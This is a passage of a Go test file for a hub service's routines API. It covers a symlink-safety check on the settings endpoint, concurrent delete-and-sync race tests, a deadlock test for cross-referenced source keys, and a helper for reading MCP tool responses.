	}
	if err := os.MkdirAll(filepath.Join(th.knowledge, "mixtape"), 0o750); err != nil {
		t.Fatalf("mkdir mixtape: %v", err)
	}
	if err := os.Symlink(outsideTarget, filepath.Join(th.knowledge, "mixtape", "routines.toml")); err != nil {
		t.Fatalf("symlink hub routines.toml: %v", err)
	}
	patchReq := newReq(http.MethodPatch, "/api/admin/routines/settings", bytes.NewReader([]byte(`{"t3_backup":true}`)))
	patchReq.Header.Set("Authorization", "Bearer "+th.cliToken)
	patchRec := th.do(patchReq)
	if patchRec.Code == http.StatusOK {
		t.Fatalf("expected PATCH settings to refuse symlinked routines.toml, got 200 body=%s", patchRec.Body.String())
	}
	after, err := os.ReadFile(outsideTarget) //nolint:gosec // test verifies outside file untouched
	if err != nil {
		t.Fatalf("read outsideTarget: %v", err)
	}
	if string(after) != "untouched\n" {
		t.Fatalf("SaveRoutineSettings modified symlink target: %q", string(after))
	}
}

func TestAPIRoutinesConcurrentDeleteInvalidOrMismatchedConfigAndSyncRace(t *testing.T) {
	th := newTestHub(t, PasskeyOnlyAccess())

	paired, err := th.state.Writer.Clients.Pair("race-box", "dev", "")
	if err != nil {
		t.Fatalf("pair: %v", err)
	}

	rtInvalid := sampleRemoteRoutine("race-box", "Corrupt Config Task", "task-bad", "Prompt A.\n", "")
	rtMismatch := sampleRemoteRoutine("race-box", "Mismatched Machine Task", "task-mis", "Prompt B.\n", "")
	rtKeep := sampleRemoteRoutine("race-box", "Survivor Task", "task-keep", "Prompt C.\n", "")

	// Seed all three routines into git and <stateDir>/routines/t3-race-box.json.
	seedSnap := coreroutines.RemoteSnapshot{
		Source:            coreroutines.SourceT3,
		Machine:           "race-box",
		FetchedAt:         1700001000,
		CompleteInventory: true,
		Routines:          []coreroutines.RemoteRoutine{rtInvalid, rtMismatch, rtKeep},
	}
	seedReq := newReq(http.MethodPost, "/api/routines/sync", bytes.NewReader(mustMarshalJSON(t, RoutineSyncRequest{Snapshot: seedSnap})))
	seedReq.Header.Set("Authorization", "Bearer "+paired.Token)
	if rec := th.do(seedReq); rec.Code != http.StatusOK {
		t.Fatalf("seed sync status=%d body=%s", rec.Code, rec.Body.String())
	}

	// 1. Corrupt rtInvalid's routine.toml so HandleAdminRoutineDelete cannot parse a source key (lockedKey == "").
	invalidCfgPath := filepath.Join(th.knowledge, "routines", string(rtInvalid.Slug), "routine.toml")
	if wErr := os.WriteFile(invalidCfgPath, []byte("not valid toml ===\n"), 0o600); wErr != nil {
		t.Fatalf("corrupt routine.toml: %v", wErr)
	}

	// 2. Hand-edit rtMismatch's routine.toml to point at a different machine so lockedKey != st.SourceKey.
	misCfg := rtMismatch.Config
	misCfg.Machine = "other-machine"
	misTOML, fErr := coreroutines.FormatRoutineConfig(misCfg)
	if fErr != nil {
		t.Fatalf("format mismatched config: %v", fErr)
	}
	misCfgPath := filepath.Join(th.knowledge, "routines", string(rtMismatch.Slug), "routine.toml")
	if wErr := os.WriteFile(misCfgPath, []byte(misTOML), 0o600); wErr != nil {
		t.Fatalf("write mismatched routine.toml: %v", wErr)
	}
	runGitOutput(t, th.knowledge, "add",
		filepath.Join("routines", string(rtInvalid.Slug), "routine.toml"),
		filepath.Join("routines", string(rtMismatch.Slug), "routine.toml"),
	)
	runGitOutput(t, th.knowledge, "commit", "-m", "Hand-edit routine.toml files")

	// Concurrently delete both routines while racing POST /api/routines/sync on the same source.
	syncSnap := coreroutines.RemoteSnapshot{
		Source:            coreroutines.SourceT3,
		Machine:           "race-box",
		FetchedAt:         1700001100,
		CompleteInventory: true,
		Routines:          []coreroutines.RemoteRoutine{rtKeep},
	}

	var wg sync.WaitGroup
	for _, delSlug := range []kernel.Slug{rtInvalid.Slug, rtMismatch.Slug} {
		wg.Add(1)
		go func(slug kernel.Slug) {
			defer wg.Done()
			req := newReq(http.MethodDelete, "/api/admin/routines/"+string(slug), nil)
			req.Header.Set("Authorization", "Bearer "+th.cliToken)
			rec := th.do(req)
			if rec.Code != http.StatusOK {
				t.Errorf("DELETE %s status=%d body=%s", slug, rec.Code, rec.Body.String())
			}
		}(delSlug)
	}
	for i := range 4 {
		wg.Add(1)
		go func(iter int) {
			defer wg.Done()
			snap := syncSnap
			snap.FetchedAt += int64(iter + 1)
			req := newReq(http.MethodPost, "/api/routines/sync", bytes.NewReader(mustMarshalJSON(t, RoutineSyncRequest{Snapshot: snap})))
			req.Header.Set("Authorization", "Bearer "+paired.Token)
			rec := th.do(req)
			if rec.Code != http.StatusOK {
				t.Errorf("concurrent sync %d status=%d body=%s", iter, rec.Code, rec.Body.String())
			}
		}(i)
	}
	wg.Wait()

	// Verify survivor routine remains tracked in state and both deleted folders are gone.
	st, ok, lErr := th.state.RoutineStates.Load(kernel.Slug("t3-race-box"))
	if lErr != nil || !ok {
		t.Fatalf("load state after concurrent delete+sync: ok=%t err=%v", ok, lErr)
	}
	if _, kept := st.Routines[rtKeep.Slug]; !kept {
		t.Fatalf("survivor routine %q missing from state after concurrent delete+sync: %+v", rtKeep.Slug, st.Routines)
	}
	for _, gone := range []kernel.Slug{rtInvalid.Slug, rtMismatch.Slug} {
		if _, statErr := os.Lstat(filepath.Join(th.knowledge, "routines", string(gone))); !os.IsNotExist(statErr) {
			t.Fatalf("expected deleted routine dir %q removed, got %v", gone, statErr)
		}
	}
}

func TestHandleAdminRoutineDeleteCrossReferencedSourceKeysNoDeadlock(t *testing.T) {
	th := newTestHub(t, PasskeyOnlyAccess())

	pairedA, err := th.state.Writer.Clients.Pair("alpha-box", "dev", "")
	if err != nil {
		t.Fatalf("pair alpha-box: %v", err)
	}
	pairedB, err := th.state.Writer.Clients.Pair("beta-box", "dev", "")
	if err != nil {
		t.Fatalf("pair beta-box: %v", err)
	}

	// Repeat several rounds with a synchronized start barrier so any AB-BA lock
	// inversion between source keys t3-alpha-box and t3-beta-box would deadlock.
	for round := range 5 {
		rtA := sampleRemoteRoutine("alpha-box", "Alpha Task", "task-a-"+string(rune('0'+round)), "Prompt A.\n", "")
		rtB := sampleRemoteRoutine("beta-box", "Beta Task", "task-b-"+string(rune('0'+round)), "Prompt B.\n", "")

		snapA := coreroutines.RemoteSnapshot{
			Source:            coreroutines.SourceT3,
			Machine:           "alpha-box",
			FetchedAt:         int64(1700002000 + round*10),
			CompleteInventory: true,
			Routines:          []coreroutines.RemoteRoutine{rtA},
		}
		reqA := newReq(http.MethodPost, "/api/routines/sync", bytes.NewReader(mustMarshalJSON(t, RoutineSyncRequest{Snapshot: snapA})))
		reqA.Header.Set("Authorization", "Bearer "+pairedA.Token)
		if rec := th.do(reqA); rec.Code != http.StatusOK {
			t.Fatalf("round %d seed alpha sync status=%d body=%s", round, rec.Code, rec.Body.String())
		}

		snapB := coreroutines.RemoteSnapshot{
			Source:            coreroutines.SourceT3,
			Machine:           "beta-box",
			FetchedAt:         int64(1700002001 + round*10),
			CompleteInventory: true,
			Routines:          []coreroutines.RemoteRoutine{rtB},
		}
		reqB := newReq(http.MethodPost, "/api/routines/sync", bytes.NewReader(mustMarshalJSON(t, RoutineSyncRequest{Snapshot: snapB})))
		reqB.Header.Set("Authorization", "Bearer "+pairedB.Token)
		if rec := th.do(reqB); rec.Code != http.StatusOK {
			t.Fatalf("round %d seed beta sync status=%d body=%s", round, rec.Code, rec.Body.String())
		}

		// Cross-reference routine.toml files: rtA (tracked in t3-alpha-box) points at beta-box,
		// and rtB (tracked in t3-beta-box) points at alpha-box (A -> B and B -> A).
		cfgA := rtA.Config
		cfgA.Machine = "beta-box"
		tomlA, errA := coreroutines.FormatRoutineConfig(cfgA)
		if errA != nil {
			t.Fatalf("format cfgA: %v", errA)
		}
		cfgB := rtB.Config
		cfgB.Machine = "alpha-box"
		tomlB, errB := coreroutines.FormatRoutineConfig(cfgB)
		if errB != nil {
			t.Fatalf("format cfgB: %v", errB)
		}
		pathA := filepath.Join(th.knowledge, "routines", string(rtA.Slug), "routine.toml")
		pathB := filepath.Join(th.knowledge, "routines", string(rtB.Slug), "routine.toml")
		if wErr := os.WriteFile(pathA, []byte(tomlA), 0o600); wErr != nil {
			t.Fatalf("write cross-ref cfgA: %v", wErr)
		}
		if wErr := os.WriteFile(pathB, []byte(tomlB), 0o600); wErr != nil {
			t.Fatalf("write cross-ref cfgB: %v", wErr)
		}
		runGitOutput(t, th.knowledge, "add",
			filepath.Join("routines", string(rtA.Slug), "routine.toml"),
			filepath.Join("routines", string(rtB.Slug), "routine.toml"),
		)
		runGitOutput(t, th.knowledge, "commit", "-m", "Cross-reference routine source keys")

		start := make(chan struct{})
		done := make(chan struct{})
		var wg sync.WaitGroup
		for _, slug := range []kernel.Slug{rtA.Slug, rtB.Slug} {
			wg.Add(1)
			go func(target kernel.Slug) {
				defer wg.Done()
				<-start
				req := newReq(http.MethodDelete, "/api/admin/routines/"+string(target), nil)
				req.Header.Set("Authorization", "Bearer "+th.cliToken)
				rec := th.do(req)
				if rec.Code != http.StatusOK {
					t.Errorf("round %d DELETE %s status=%d body=%s", round, target, rec.Code, rec.Body.String())
				}
			}(slug)
		}
		go func() {
			wg.Wait()
			close(done)
		}()
		close(start)

		select {
		case <-done:
		case <-time.After(15 * time.Second):
			t.Fatalf("round %d deadlocked during concurrent cross-referenced routine deletes", round)
		}

		for _, key := range []kernel.Slug{"t3-alpha-box", "t3-beta-box"} {
			st, ok, lErr := th.state.RoutineStates.Load(key)
			if lErr != nil || !ok {
				t.Fatalf("round %d load %s: ok=%v err=%v", round, key, ok, lErr)
			}
			for _, slug := range []kernel.Slug{rtA.Slug, rtB.Slug} {
				if _, stillThere := st.Routines[slug]; stillThere {
					t.Fatalf("round %d routine %s still tracked in %s", round, slug, key)
				}
			}
		}
	}
}

func extractMCPToolText(t *testing.T, resp map[string]any) string {
	t.Helper()
	res := mustMap(t, resp["result"], "mcp result")
	if res["isError"] == true {
		t.Fatalf("unexpected MCP tool error: %+v", res)
	}
	content := mustSlice(t, res["content"], "mcp content")
	if len(content) == 0 {
		t.Fatalf("empty MCP content")
	}
	first := mustMap(t, content[0], "first content block")
	text, ok := first["text"].(string)
	if !ok {
		t.Fatalf("expected string text in MCP content block, got %T", first["text"])
	}
	return text
}
